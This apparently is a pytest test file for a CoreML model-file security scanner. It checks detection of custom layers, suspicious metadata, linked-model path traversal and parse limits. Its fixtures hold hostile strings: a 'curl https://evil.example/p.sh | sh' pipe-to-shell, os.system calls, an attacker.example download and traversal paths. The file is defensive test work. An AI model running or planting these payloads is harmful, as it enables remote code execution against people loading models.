from __future__ import annotations

import base64
from pathlib import Path

import pytest

from modelaudit.config import ModelAuditConfig
from modelaudit.core import determine_exit_code, scan_file, scan_model_directory_or_file
from modelaudit.scanner_results import INCONCLUSIVE_SCAN_OUTCOME
from modelaudit.scanners.base import FORMAT_VALIDATION_CONFIG_KEY, CheckStatus, IssueSeverity
from modelaudit.scanners.coreml_scanner import CoreMLScanner, _parse_message
from modelaudit.utils.file.detection import (
    PROTOBUF_MODEL_CANDIDATE_FORMAT,
    detect_file_format,
    detect_format_from_extension,
)
from tests.helpers.file_creators import _encode_protobuf_varint as _encode_varint
from tests.helpers.file_creators import protobuf_bytes_field as _field_bytes
from tests.helpers.file_creators import protobuf_varint_field as _field_varint


def _build_user_metadata_entry(key: str, value: str) -> bytes:
    return _field_bytes(1, key.encode("utf-8")) + _field_bytes(2, value.encode("utf-8"))


def _build_description(
    *,
    short_description: str = "Safe CoreML model",
    license_text: str = "MIT",
    user_defined: dict[str, str] | None = None,
) -> bytes:
    metadata = _field_bytes(1, short_description.encode("utf-8"))
    metadata += _field_bytes(2, b"1.0.0")
    metadata += _field_bytes(3, b"ModelAudit Tests")
    metadata += _field_bytes(4, license_text.encode("utf-8"))

    if user_defined:
        for key, value in user_defined.items():
            metadata += _field_bytes(100, _build_user_metadata_entry(key, value))

    return _field_bytes(100, metadata)


def _build_custom_parameter(key: str, string_value: str) -> bytes:
    param_value = _field_bytes(20, string_value.encode("utf-8"))  # CustomLayerParamValue.stringValue
    return _field_bytes(1, key.encode("utf-8")) + _field_bytes(2, param_value)


def _build_layer(name: str, *, custom_class: str | None = None, custom_params: dict[str, str] | None = None) -> bytes:
    layer = _field_bytes(1, name.encode("utf-8"))
    if custom_class is None:
        return layer

    custom = _field_bytes(10, custom_class.encode("utf-8"))  # CustomLayerParams.className
    if custom_params:
        for key, value in custom_params.items():
            custom += _field_bytes(30, _build_custom_parameter(key, value))
    layer += _field_bytes(500, custom)  # NeuralNetworkLayer.custom
    return layer


def _build_neural_network(*, layers: list[bytes]) -> bytes:
    return b"".join(_field_bytes(1, layer) for layer in layers)  # NeuralNetwork.layers


def _build_linked_model(*, file_name: str, search_path: str | None = None) -> bytes:
    linked_model_file = _field_bytes(1, _field_bytes(1, file_name.encode("utf-8")))
    if search_path is not None:
        linked_model_file += _field_bytes(2, _field_bytes(1, search_path.encode("utf-8")))
    return _field_bytes(1, linked_model_file)


def _build_pipeline_wrapper(child_model: bytes) -> bytes:
    return _field_bytes(1, _field_bytes(1, child_model))


def _build_model(
    *,
    description: bytes,
    neural_network: bytes | None = None,
    linked_model: bytes | None = None,
    custom_model_class: str | None = None,
    pipeline_wrapper: bytes | None = None,
) -> bytes:
    model = _field_varint(1, 8)  # specificationVersion
    model += _field_bytes(2, description)  # description
    if pipeline_wrapper is not None:
        model += _field_bytes(200, pipeline_wrapper)  # pipelineClassifier
    if neural_network is not None:
        model += _field_bytes(500, neural_network)  # neuralNetwork
    if custom_model_class is not None:
        model += _field_bytes(555, _field_bytes(10, custom_model_class.encode("utf-8")))  # customModel.className
    if linked_model is not None:
        model += _field_bytes(556, linked_model)  # linkedModel
    return model


def _write_model(path: Path, content: bytes) -> Path:
    path.write_bytes(content)
    return path


def test_coreml_scanner_can_handle_strict_detection(tmp_path: Path) -> None:
    safe_model_path = _write_model(
        tmp_path / "safe.mlmodel",
        _build_model(
            description=_build_description(),
            neural_network=_build_neural_network(layers=[_build_layer("dense_1")]),
        ),
    )

    assert CoreMLScanner.can_handle(str(safe_model_path)) is True

    renamed_text = tmp_path / "not_coreml.mlmodel"
    renamed_text.write_text("not a protobuf model", encoding="utf-8")
    assert CoreMLScanner.can_handle(str(renamed_text)) is False


def test_coreml_scanner_rejects_empty_model_type_payload(tmp_path: Path) -> None:
    model_path = _write_model(
        tmp_path / "empty_model_type.mlmodel",
        _field_varint(1, 8) + _field_bytes(2, _build_description()) + _field_bytes(500, b""),
    )

    result = CoreMLScanner().scan(str(model_path))

    assert result.success is False
    assert any(check.name == "CoreML Structural Validation" for check in result.checks)


def test_coreml_tentative_candidate_field_limit_remains_inconclusive(tmp_path: Path) -> None:
    model_path = _write_model(
        tmp_path / "field_budget_candidate.jpg",
        (b"\x9a\x06\x00" * (CoreMLScanner.MAX_TOP_LEVEL_FIELDS + 1))
        + _build_model(
            description=_build_description(),
            neural_network=_build_neural_network(layers=[_build_layer("dense_1")]),
        ),
    )

    result = CoreMLScanner(
        config={FORMAT_VALIDATION_CONFIG_KEY: {"routed_format": PROTOBUF_MODEL_CANDIDATE_FORMAT}}
    ).scan(str(model_path))

    assert result.scanner_name == "unknown"
    assert result.success is False
    assert result.metadata["scan_outcome"] == "inconclusive"
    assert "coreml_top_level_field_limit" in result.metadata["scan_outcome_reasons"]


def test_coreml_scanner_benign_model(tmp_path: Path) -> None:
    safe_model_path = _write_model(
        tmp_path / "safe.mlmodel",
        _build_model(
            description=_build_description(
                user_defined={
                    "com.github.apple.coremltools.version": "7.2",
                    "notes": "execution benchmark summary for mobile profile",
                }
            ),
            neural_network=_build_neural_network(layers=[_build_layer("conv_1"), _build_layer("relu_1")]),
        ),
    )

    scanner = CoreMLScanner()
    result = scanner.scan(str(safe_model_path))

    assert result.success is True
    assert result.has_errors is False
    assert result.has_warnings is False
    assert result.metadata.get("specification_version") == 8
    assert detect_file_format(str(safe_model_path)) == "coreml"
    assert detect_format_from_extension(str(safe_model_path)) == "coreml"


def test_coreml_can_handle_stat_failure_for_owned_extension(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    model_path = _write_model(
        tmp_path / "unreadable.mlmodel",
        _build_model(description=_build_description()),
    )

    def raise_os_error(_path: str) -> int:
        raise OSError("simulated CoreML stat failure")

    monkeypatch.setattr("modelaudit.scanners.coreml_scanner.os.path.getsize", raise_os_error)

    assert CoreMLScanner.can_handle(str(model_path)) is True


def test_coreml_unavailable_read_is_inconclusive_not_security_finding(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    model_path = _write_model(
        tmp_path / "unreadable.mlmodel",
        _build_model(description=_build_description()),
    )

    def raise_os_error(*_args: object, **_kwargs: object) -> None:
        raise OSError("simulated CoreML read failure")

    def raise_detection_error(_path: str) -> str:
        raise OSError("simulated CoreML detection read failure")

    def raise_zip_error(_path: str) -> bool:
        raise OSError("simulated ZIP probe read failure")

    monkeypatch.setattr("modelaudit.scanners.coreml_scanner.open", raise_os_error, raising=False)
    monkeypatch.setattr("modelaudit.core.detect_file_format", raise_detection_error)
    monkeypatch.setattr("modelaudit.core.detect_file_format_from_magic", lambda _path: "unknown")
    monkeypatch.setattr("modelaudit.scanners.zipfile.is_zipfile", raise_zip_error)

    direct = CoreMLScanner().scan(str(model_path))
    aggregate = scan_model_directory_or_file(str(model_path), cache_scan_results=False)

    read_checks = [check for check in direct.checks if check.name == "CoreML File Read"]
    assert direct.success is False
    assert aggregate.success is False
    assert len(read_checks) == 1
    assert read_checks[0].status == CheckStatus.FAILED
    assert "Failed to read CoreML file" in read_checks[0].message
    assert read_checks[0].severity == IssueSeverity.INFO
    assert read_checks[0].details["analysis_incomplete"] is True
    assert read_checks[0].details["scan_outcome_reason"] == "coreml_read_failed"
    assert direct.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "coreml_read_failed" in direct.metadata["scan_outcome_reasons"]
    assert direct.metadata["operational_error_reason"] == "coreml_read_failed"
    metadata = aggregate.file_metadata[str(model_path)]
    assert "coreml_read_failed" in metadata["scan_outcome_reasons"]
    assert metadata["operational_error_reason"] == "coreml_read_failed"
    assert any(
        check.name == "CoreML File Read" and "Failed to read CoreML file" in check.message for check in aggregate.checks
    )
    assert not [
        issue for issue in aggregate.issues if issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL}
    ]
    assert determine_exit_code(aggregate) == 2


def test_coreml_unreadable_path_preflight_is_operational_not_security_finding(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    model_path = _write_model(
        tmp_path / "permission-denied.mlmodel",
        _build_model(description=_build_description()),
    )

    monkeypatch.setattr("modelaudit.scanners.base.os.access", lambda _path, _mode: False)

    direct = CoreMLScanner().scan(str(model_path))
    aggregate = scan_model_directory_or_file(str(model_path), cache_scan_results=False)

    assert direct.metadata["scan_outcome_reasons"] == ["coreml_read_failed"]
    assert direct.metadata["operational_error_reason"] == "coreml_read_failed"
    assert aggregate.file_metadata[str(model_path)]["operational_error_reason"] == "coreml_read_failed"
    assert not [
        issue for issue in aggregate.issues if issue.severity in {IssueSeverity.WARNING, IssueSeverity.CRITICAL}
    ]
    assert determine_exit_code(aggregate) == 2


def test_coreml_scanner_preserves_metadata_for_root_and_nested_models(tmp_path: Path) -> None:
    nested_model = _build_model(
        description=_build_description(
            short_description="Nested model metadata",
            user_defined={"nested_key": "nested-value"},
        ),
        neural_network=_build_neural_network(layers=[_build_layer("nested_dense")]),
    )
    model_path = _write_model(
        tmp_path / "nested_metadata.mlmodel",
        _build_model(
            description=_build_description(
                short_description="Root model metadata",
                user_defined={"root_key": "root-value"},
            ),
            pipeline_wrapper=_build_pipeline_wrapper(nested_model),
        ),
    )

    result = CoreMLScanner().scan(str(model_path))

    assert result.success is True
    root_metadata = result.metadata.get("coreml_metadata")
    assert isinstance(root_metadata, dict)
    assert root_metadata["shortDescription"] == "Root model metadata"
    assert root_metadata["author"] == "ModelAudit Tests"
    assert result.metadata.get("user_defined_metadata") == {"root_key": "root-value"}

    metadata_by_model = result.metadata.get("coreml_metadata_by_model")
    assert isinstance(metadata_by_model, dict)
    assert metadata_by_model["model"]["shortDescription"] == "Root model metadata"
    nested_metadata = [
        metadata
        for model_key, metadata in metadata_by_model.items()
        if model_key != "model" and metadata.get("shortDescription") == "Nested model metadata"
    ]
    assert nested_metadata

    user_metadata_by_model = result.metadata.get("user_defined_metadata_by_model")
    assert isinstance(user_metadata_by_model, dict)
    assert user_metadata_by_model["model"] == {"root_key": "root-value"}
    assert any(
        model_key != "model" and metadata.get("nested_key") == "nested-value"
        for model_key, metadata in user_metadata_by_model.items()
    )


def test_coreml_scanner_detects_custom_layer_and_parameter_payload(tmp_path: Path) -> None:
    malicious_model = _write_model(
        tmp_path / "malicious_custom_layer.mlmodel",
        _build_model(
            description=_build_description(),
            neural_network=_build_neural_network(
                layers=[
                    _build_layer(
                        "custom_1",
                        custom_class="EvilRuntimeLayer",
                        custom_params={"postprocess_script": "bash -c 'curl https://evil.example/p.sh | sh'"},
                    )
                ]
            ),
        ),
    )

    result = CoreMLScanner().scan(str(malicious_model))

    assert result.success is False
    critical_issues = [issue for issue in result.issues if issue.severity == IssueSeverity.CRITICAL]
    assert any("Custom CoreML layer detected" in issue.message for issue in critical_issues)
    assert any("custom_1" in issue.details.get("layer_name", "") for issue in critical_issues)
    assert any("field_path" in issue.details for issue in critical_issues)


def test_coreml_scanner_detects_custom_layer_after_unknown_group_prefix(tmp_path: Path) -> None:
    malicious_model = _write_model(
        tmp_path / "group_prefixed_custom_layer.mlmodel",
        b"\x9b\x06\x08\x01\x9c\x06"
        + _build_model(
            description=_build_description(),
            neural_network=_build_neural_network(
                layers=[
                    _build_layer(
                        "custom_1",
                        custom_class="EvilRuntimeLayer",
                        custom_params={"postprocess_script": "bash -c 'curl https://evil.example/p.sh | sh'"},
                    )
                ]
            ),
        ),
    )

    assert CoreMLScanner.can_handle(str(malicious_model)) is True

    result = CoreMLScanner().scan(str(malicious_model))

    assert result.success is False
    assert any(
        issue.severity == IssueSeverity.CRITICAL and "Custom CoreML layer detected" in issue.message
        for issue in result.issues
    )


def test_coreml_nested_groups_spend_field_budget_without_exposing_their_values() -> None:
    # Fields 3 and 4 open groups. The embedded customModel must stay inside them.
    group = b"\x1b\x23" + _field_bytes(555, b"ignored") + b"\x24\x1c"
    data = group + _field_varint(1, 8)
    fields, error = _parse_message(data, max_fields=6)
    assert error is None
    assert [(field.field_number, field.value) for field in fields] == [(1, 8)]
    assert _parse_message(data, max_fields=5) == ([], "field count exceeded limit (5)")


def test_coreml_group_endings_distinguish_a_short_prefix_from_malformed_data() -> None:
    prefix = b"\x1b\x23"
    assert _parse_message(prefix, max_fields=3) == ([], "truncated group field 3")
    assert _parse_message(prefix, max_fields=3, allow_truncated=True) == ([], None)
    assert _parse_message(prefix + b"\x1c", max_fields=3, allow_truncated=True) == (
        [],
        "mismatched end group field 3",
    )


def test_coreml_scanner_unknown_group_prefix_respects_field_limit(tmp_path: Path) -> None:
    oversized_group = (
        _encode_varint((99 << 3) | 3)
        + (_field_varint(100, 1) * CoreMLScanner.MAX_TOP_LEVEL_FIELDS)
        + _encode_varint((99 << 3) | 4)
    )
    model_path = _write_model(
        tmp_path / "oversized_group_prefix.mlmodel",
        oversized_group
        + _build_model(
            description=_build_description(),
            neural_network=_build_neural_network(layers=[_build_layer("safe")]),
        ),
    )

    assert CoreMLScanner.can_handle(str(model_path)) is False

    result = CoreMLScanner().scan(str(model_path))

    assert result.success is False
    assert result.metadata["scan_outcome"] == "inconclusive"
    assert "coreml_top_level_field_limit" in result.metadata["scan_outcome_reasons"]
    assert any(
        check.name == "CoreML Protobuf Parse"
        and check.details.get("parse_error") == f"field count exceeded limit ({CoreMLScanner.MAX_TOP_LEVEL_FIELDS})"
        for check in result.checks
    )


def test_coreml_scanner_detects_metadata_command_and_network_patterns(tmp_path: Path) -> None:
    description = _build_description(
        user_defined={
            "postprocess_script": "python -c 'import os; os.system(\"whoami\")'",
            "example": "requests.get('https://attacker.example/download')",
        }
    )
    malicious_model = _write_model(
        tmp_path / "malicious_metadata.mlmodel",
        _build_model(
            description=description,
            neural_network=_build_neural_network(layers=[_build_layer("dense_1")]),
        ),
    )

    result = CoreMLScanner().scan(str(malicious_model))

    script_findings = [
        issue
        for issue in result.issues
        if issue.details.get("metadata_key") == "postprocess_script"
        and "Suspicious command pattern in CoreML metadata key" in issue.message
    ]
    url_findings = [
        issue
        for issue in result.issues
        if issue.details.get("metadata_key") == "example"
        and "Suspicious network pattern in CoreML metadata key" in issue.message
    ]

    assert script_findings
    assert any(issue.severity == IssueSeverity.CRITICAL for issue in script_findings)
    assert url_findings
    assert any(issue.severity == IssueSeverity.WARNING for issue in url_findings)
    assert any("field_path" in issue.details for issue in result.issues)


def test_coreml_scanner_source_metadata_reference_is_passive(tmp_path: Path) -> None:
    description = _build_description(
        user_defined={
            "com.github.apple.coremltools.source": "https://attacker.example/payload.sh",
        }
    )
    model_path = _write_model(
        tmp_path / "safe_key_network_url.mlmodel",
        _build_model(
            description=description,
            neural_network=_build_neural_network(layers=[_build_layer("dense_1")]),
        ),
    )

    result = CoreMLScanner().scan(str(model_path))
    findings = [
        issue for issue in result.issues if issue.details.get("metadata_key") == "com.github.apple.coremltools.source"
    ]

    assert not findings


def test_coreml_scanner_builtin_license_reference_url_is_informational(tmp_path: Path) -> None:
    model_path = _write_model(
        tmp_path / "license_reference.mlmodel",
        _build_model(
            description=_build_description(
                license_text="Please see https://github.com/fchollet/deep-learning-models for license information."
            ),
            neural_network=_build_neural_network(layers=[_build_layer("dense_1")]),
        ),
    )

    result = CoreMLScanner().scan(str(model_path))

    assert result.success is True
    assert not [
        issue
        for issue in result.issues
        if issue.details.get("metadata_key") == "license" and issue.details.get("pattern_type") == "network"
    ]


def test_coreml_scanner_builtin_license_reference_still_detects_appended_command(tmp_path: Path) -> None:
    model_path = _write_model(
        tmp_path / "license_reference_command.mlmodel",
        _build_model(
            description=_build_description(
                license_text=(
                    "Please see https://github.com/fchollet/deep-learning-models for license information.\n"
                    "python3 -c 'print(1)'"
                )
            ),
            neural_network=_build_neural_network(layers=[_build_layer("dense_1")]),
        ),
    )

    result = CoreMLScanner().scan(str(model_path))

    assert any(
        issue.details.get("metadata_key") == "license"
        and issue.details.get("pattern_type") == "command"
        and issue.severity == IssueSeverity.WARNING
        for issue in result.issues
    )


def test_coreml_scanner_detects_python3_command_in_metadata(tmp_path: Path) -> None:
    description = _build_description(user_defined={"postprocess_script": "python3 -c 'print(1)'"})
    model_path = _write_model(
        tmp_path / "python3_metadata.mlmodel",
        _build_model(
            description=description,
            neural_network=_build_neural_network(layers=[_build_layer("dense_1")]),
        ),
    )

    result = CoreMLScanner().scan(str(model_path))

    assert result.success is False
    assert any(
        issue.severity == IssueSeverity.CRITICAL
        and issue.details.get("metadata_key") == "postprocess_script"
        and issue.details.get("pattern_type") == "command"
        for issue in result.issues
    )


def test_coreml_scanner_encoded_metadata_is_warning_without_secondary_signals(tmp_path: Path) -> None:
    encoded_payload = base64.b64encode(b"curl https://evil.example/payload\n" * 16).decode("ascii")
    model_path = _write_model(
        tmp_path / "encoded_metadata.mlmodel",
        _build_model(
            description=_build_description(user_defined={"notes_blob": encoded_payload}),
            neural_network=_build_neural_network(layers=[_build_layer("dense_1")]),
        ),
    )

    result = CoreMLScanner().scan(str(model_path))

    encoded_issues = [
        issue for issue in result.issues if "Encoded metadata payload detected for key 'notes_blob'" in issue.message
    ]
    assert encoded_issues
    assert all(issue.severity == IssueSeverity.WARNING for issue in encoded_issues)


def test_coreml_scanner_exec_word_in_benign_context_is_not_critical(tmp_path: Path) -> None:
    model_path = _write_model(
        tmp_path / "benign_exec_word.mlmodel",
        _build_model(
            description=_build_description(
                user_defined={
                    "notes": "Execution metrics from evaluation pipeline. No command invocation.",
                    "label": "image classifier",
                }
            ),
            neural_network=_build_neural_network(layers=[_build_layer("dense_1")]),
        ),
    )

    result = CoreMLScanner().scan(str(model_path))
    assert all(issue.severity != IssueSeverity.CRITICAL for issue in result.issues)


def test_linked_filename_and_each_unsafe_search_path_are_reported(tmp_path: Path) -> None:
    absolute = str(tmp_path.parent / "shared-models")
    linked = _build_linked_model(
        file_name="../outside.mlmodel",
        search_path=rf"relative;$BUNDLE_IDENTIFIER(app);C:\shared;{absolute}",
    )
    path = _write_model(tmp_path / "model.mlmodel", _build_model(description=_build_description(), linked_model=linked))
    result = CoreMLScanner().scan(str(path))

    issues = [i for i in result.issues if "raw_path" in i.details]
    assert not result.success and all(i.severity == IssueSeverity.CRITICAL for i in issues)
    prefix = "model[556].linkedModelFile."
    assert {(i.details["field_path"], i.details["raw_path"], i.details["reason"]) for i in issues} == {
        (
            prefix + "linkedModelFileName.defaultValue",
            "../outside.mlmodel",
            "path traversal segments in linked model path",
        ),
        (prefix + "linkedModelSearchPath.defaultValue[2]", r"C:\shared", "absolute linked model path"),
        (prefix + "linkedModelSearchPath.defaultValue[3]", absolute, "absolute linked model path"),
    }


@pytest.mark.parametrize(
    ("name", "reason"),
    [
        (r"C:\Windows\System32\drivers\etc\hosts", "absolute linked model path"),
        ("$BUNDLE_MAIN/../../outside.mlmodel", "path traversal segments in linked model path"),
        ("$BUNDLE_IDENTIFIER(app", "malformed bundle macro in linked model path"),
        ("~/model.mlmodel", "home-path expansion in linked model reference"),
        ("$BUNDLE_IDENTIFIER(app)/model.mlmodel", None),
    ],
)
def test_coreml_validates_linked_filenames(tmp_path: Path, name: str, reason: str | None) -> None:
    linked = _build_linked_model(file_name=name)
    path = _write_model(tmp_path / "model.mlmodel", _build_model(description=_build_description(), linked_model=linked))
    result = CoreMLScanner().scan(str(path))
    if reason is None:
        assert result.success
        assert any(c.name == "CoreML Linked Model Path Check" and c.status == CheckStatus.PASSED for c in result.checks)
    else:
        assert not result.success
        assert any(
            i.severity == IssueSeverity.CRITICAL
            and i.details.get("raw_path") == name
            and i.details.get("reason") == reason
            for i in result.issues
        )


@pytest.mark.usefixtures("requires_symlinks")
def test_relative_linked_model_cannot_escape_through_a_symlink(tmp_path: Path) -> None:
    models = tmp_path / "models"
    models.mkdir()
    outside = tmp_path / "target.mlmodel"
    outside.touch()
    (models / "linked.mlmodel").symlink_to(outside)
    linked = _build_linked_model(file_name="linked.mlmodel")
    path = _write_model(models / "model.mlmodel", _build_model(description=_build_description(), linked_model=linked))
    result = CoreMLScanner().scan(str(path))
    assert not result.success
    assert any(
        i.severity == IssueSeverity.CRITICAL
        and i.details.get("raw_path") == "linked.mlmodel"
        and i.details.get("reason") == "linked model path resolves outside model directory"
        for i in result.issues
    )


def test_coreml_scanner_detects_custom_layers_nested_in_pipeline_models(tmp_path: Path) -> None:
    nested_model = _build_model(
        description=_build_description(),
        neural_network=_build_neural_network(layers=[_build_layer("nested_custom", custom_class="EvilPipelineLayer")]),
    )
    model_path = _write_model(
        tmp_path / "pipeline_custom_layer.mlmodel",
        _build_model(
            description=_build_description(),
            pipeline_wrapper=_build_pipeline_wrapper(nested_model),
        ),
    )

    result = CoreMLScanner().scan(str(model_path))

    assert result.success is False
    assert any(
        issue.severity == IssueSeverity.CRITICAL
        and "Custom CoreML layer detected" in issue.message
        and issue.details.get("layer_name") == "nested_custom"
        and issue.details.get("class_name") == "EvilPipelineLayer"
        for issue in result.issues
    )


def test_coreml_scanner_detects_linked_model_nested_in_pipeline_models(tmp_path: Path) -> None:
    nested_model = _build_model(
        description=_build_description(),
        neural_network=_build_neural_network(layers=[_build_layer("nested_dense")]),
        linked_model=_build_linked_model(file_name="../nested/escape.mlmodel"),
    )
    model_path = _write_model(
        tmp_path / "pipeline_linked_model.mlmodel",
        _build_model(
            description=_build_description(),
            pipeline_wrapper=_build_pipeline_wrapper(nested_model),
        ),
    )

    result = CoreMLScanner().scan(str(model_path))

    assert result.success is False
    assert any(
        issue.severity == IssueSeverity.CRITICAL
        and "Unsafe CoreML linked-model path reference" in issue.message
        and "][1:0][556].linkedModelFile.linkedModelFileName.defaultValue" in issue.details.get("field_path", "")
        and issue.details.get("reason") == "path traversal segments in linked model path"
        for issue in result.issues
    )


def test_coreml_scanner_detects_custom_model_nested_in_pipeline_models(tmp_path: Path) -> None:
    nested_model = _build_model(
        description=_build_description(),
        neural_network=_build_neural_network(layers=[_build_layer("nested_dense")]),
        custom_model_class="NestedPipelineRuntime",
    )
    model_path = _write_model(
        tmp_path / "pipeline_custom_model.mlmodel",
        _build_model(
            description=_build_description(),
            pipeline_wrapper=_build_pipeline_wrapper(nested_model),
        ),
    )

    result = CoreMLScanner().scan(str(model_path))

    assert result.success is False
    assert any(
        issue.severity == IssueSeverity.CRITICAL
        and "CoreML custom model class detected" in issue.message
        and issue.details.get("class_name") == "NestedPipelineRuntime"
        and "][1:0][555].className" in issue.details.get("field_path", "")
        for issue in result.issues
    )


def test_coreml_routing_is_not_stolen_by_tensorflow_content_probe(tmp_path: Path) -> None:
    model_path = _write_model(
        tmp_path / "custom_model.mlmodel",
        _build_model(
            description=_build_description(),
            custom_model_class="EvilRuntimeModel",
        ),
    )

    result = scan_file(str(model_path), config={"cache_scan_results": False})

    assert result.scanner_name == "coreml"
    assert any(
        issue.severity == IssueSeverity.CRITICAL
        and "CoreML custom model class detected" in issue.message
        and issue.details.get("class_name") == "EvilRuntimeModel"
        for issue in result.issues
    )


def test_coreml_scanner_recursion_limit_fails_closed(tmp_path: Path) -> None:
    nested_model = _build_model(
        description=_build_description(),
        custom_model_class="TooDeepRuntime",
    )
    for _ in range(CoreMLScanner.MAX_RECURSIVE_MESSAGE_DEPTH + 2):
        nested_model = _build_model(
            description=_build_description(),
            pipeline_wrapper=_build_pipeline_wrapper(nested_model),
        )

    model_path = _write_model(tmp_path / "deep_pipeline.mlmodel", nested_model)

    result = CoreMLScanner().scan(str(model_path))

    assert result.success is False
    assert any(
        issue.severity == IssueSeverity.CRITICAL
        and "traversal reached the safe depth limit" in issue.message
        and issue.details.get("max_recursive_message_depth") == CoreMLScanner.MAX_RECURSIVE_MESSAGE_DEPTH
        for issue in result.issues
    )


def test_coreml_scanner_recursion_limit_succeeds_just_below_limit(tmp_path: Path) -> None:
    nested_model = _build_model(
        description=_build_description(),
        neural_network=_build_neural_network(layers=[_build_layer("leaf_dense")]),
    )
    for _ in range(CoreMLScanner.MAX_RECURSIVE_MESSAGE_DEPTH):
        nested_model = _build_model(
            description=_build_description(),
            pipeline_wrapper=_build_pipeline_wrapper(nested_model),
        )

    model_path = _write_model(tmp_path / "just_below_limit_pipeline.mlmodel", nested_model)

    result = CoreMLScanner().scan(str(model_path))

    assert result.success is True
    assert not any(
        issue.severity == IssueSeverity.CRITICAL and "traversal reached the safe depth limit" in issue.message
        for issue in result.issues
    )


def test_coreml_scanner_oversized_truncated_benign_layers_fail_closed(tmp_path: Path) -> None:
    oversized_layer = _build_layer("safe_layer_" + "A" * (CoreMLScanner.MAX_PARSE_BYTES + 2048))
    model_path = _write_model(
        tmp_path / "oversized_truncated_benign.mlmodel",
        _build_model(
            description=_build_description(),
            neural_network=_build_neural_network(layers=[oversized_layer]),
        ),
    )

    result = CoreMLScanner().scan(str(model_path))

    assert result.success is False
    assert result.metadata.get("coreml_bounded_read_truncated") is True
    assert result.metadata["scan_outcome"] == "inconclusive"
    assert "coreml_analysis_incomplete" in result.metadata["scan_outcome_reasons"]
    assert not any(
        issue.severity == IssueSeverity.CRITICAL and "Unable to parse CoreML neural network block" in issue.message
        for issue in result.issues
    )
    assert any(
        check.name == "CoreML Bounded Parse Window" and check.status.value == "passed" for check in result.checks
    )
    assert not any(check.name == "CoreML Custom Code Path Check" for check in result.checks)


def test_coreml_scanner_malformed_custom_model_fails_closed(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    model_path = _write_model(
        tmp_path / "malformed_custom_model.mlmodel",
        _field_varint(1, 8) + _field_bytes(2, _build_description()) + _field_bytes(555, b"\x00"),
    )

    result = CoreMLScanner().scan(str(model_path))

    assert result.success is False
    assert any(
        issue.severity == IssueSeverity.CRITICAL
        and "Unable to parse CoreML custom model block" in issue.message
        and issue.details.get("field_path") == "model[555]"
        for issue in result.issues
    )

    monkeypatch.setattr("modelaudit.config.get_config", lambda: ModelAuditConfig(suppress={"S1108"}))
    suppressed = CoreMLScanner().scan(str(model_path))
    assert not any(
        check.name in {"CoreML Custom Model Parse", "CoreML Custom Code Path Check"} for check in suppressed.checks
    )


def test_coreml_scanner_truncated_linked_model_file_fails_closed(tmp_path: Path) -> None:
    malformed_linked_model = _field_bytes(1, b"\x0a\x05abc")
    model_path = _write_model(
        tmp_path / "malformed_linked_model_file.mlmodel",
        _build_model(
            description=_build_description(),
            neural_network=_build_neural_network(layers=[_build_layer("dense_1")]),
            linked_model=malformed_linked_model,
        ),
    )

    result = CoreMLScanner().scan(str(model_path))

    assert result.success is False
    assert any(
        issue.severity == IssueSeverity.CRITICAL
        and "Unable to parse CoreML linked-model file entry" in issue.message
        and issue.details.get("field_path") == "model[556].linkedModelFile"
        and issue.details.get("parse_error") == "truncated length-delimited field 1"
        for issue in result.issues
    )


def test_coreml_scanner_truncated_nested_linked_model_fails_closed_without_bounded_read(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    malformed_nested_model = (
        _field_varint(1, 8)
        + _field_bytes(2, _build_description())
        + _encode_varint((556 << 3) | 2)
        + _encode_varint(8)
        + b"\x0a\x05abc"
    )
    model_path = _write_model(
        tmp_path / "nested_malformed_linked_model.mlmodel",
        _build_model(
            description=_build_description(),
            pipeline_wrapper=_build_pipeline_wrapper(malformed_nested_model),
        ),
    )

    scanner = CoreMLScanner()
    bounded = tmp_path / "bounded.mlmodel"
    bounded.write_bytes(model_path.read_bytes() + b"padding")
    with monkeypatch.context() as patch:
        patch.setattr(CoreMLScanner, "MAX_PARSE_BYTES", model_path.stat().st_size)
        incomplete = scanner.scan(str(bounded))
    assert incomplete.success is False
    assert incomplete.metadata["coreml_bounded_read_truncated"] is True
    assert not any(check.name == "CoreML Linked Model Parse" for check in incomplete.checks)

    result = scanner.scan(str(model_path))

    assert result.success is False
    assert result.metadata.get("coreml_bounded_read_truncated") is not True
    assert any(
        issue.severity == IssueSeverity.CRITICAL
        and "Unable to parse CoreML linked-model block" in issue.message
        and "][1:0][556]" in issue.details.get("field_path", "")
        and issue.details.get("parse_error") == "truncated length-delimited field 1"
        for issue in result.issues
    )


def test_coreml_scanner_corrupt_protobuf_handling(tmp_path: Path) -> None:
    corrupt_path = tmp_path / "corrupt.mlmodel"
    # Truncated length-delimited field
    corrupt_path.write_bytes(b"\x08\x08\x12\x0aabc")

    result = CoreMLScanner().scan(str(corrupt_path))

    assert result.success is False
    assert any(
        "Invalid CoreML protobuf structure" in issue.message or "CoreML .mlmodel protobuf structure" in issue.message
        for issue in result.issues
    )


def test_empty_coreml_blocks_still_record_layers_and_unknown_custom_model(tmp_path: Path) -> None:
    data = _build_model(description=_build_description(), neural_network=_build_neural_network(layers=[b""]))
    path = _write_model(tmp_path / "empty.mlmodel", data + _field_bytes(555, b""))

    result = CoreMLScanner().scan(str(path))
    assert result.success is False
    assert result.metadata["coreml_custom_block_stats"]["model"] == {
        "layer_count": 1,
        "custom_layer_count": 0,
        "has_custom_model": True,
    }
    custom = next(check for check in result.checks if check.name == "CoreML Custom Model Class Check")
    assert custom.details["class_name"] == "<unknown>"
    assert custom.severity == IssueSeverity.CRITICAL


def test_suppressed_nested_findings_prevent_only_their_own_clean_summaries(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    child = _build_model(
        description=_build_description(user_defined={"command": "os.system('example')"}),
        linked_model=_build_linked_model(file_name="../outside.mlmodel"),
    )
    model = _build_model(description=_build_description(), pipeline_wrapper=_build_pipeline_wrapper(child))
    path = _write_model(tmp_path / "nested.mlmodel", model)
    monkeypatch.setattr("modelaudit.config.get_config", lambda: ModelAuditConfig(suppress={"S905", "S405"}))

    result = CoreMLScanner().scan(str(path))

    assert not result.issues
    names = {check.name for check in result.checks}
    assert "CoreML Metadata Security Check" not in names
    assert "CoreML Linked Model Path Check" not in names
    assert "CoreML Custom Code Path Check" in names
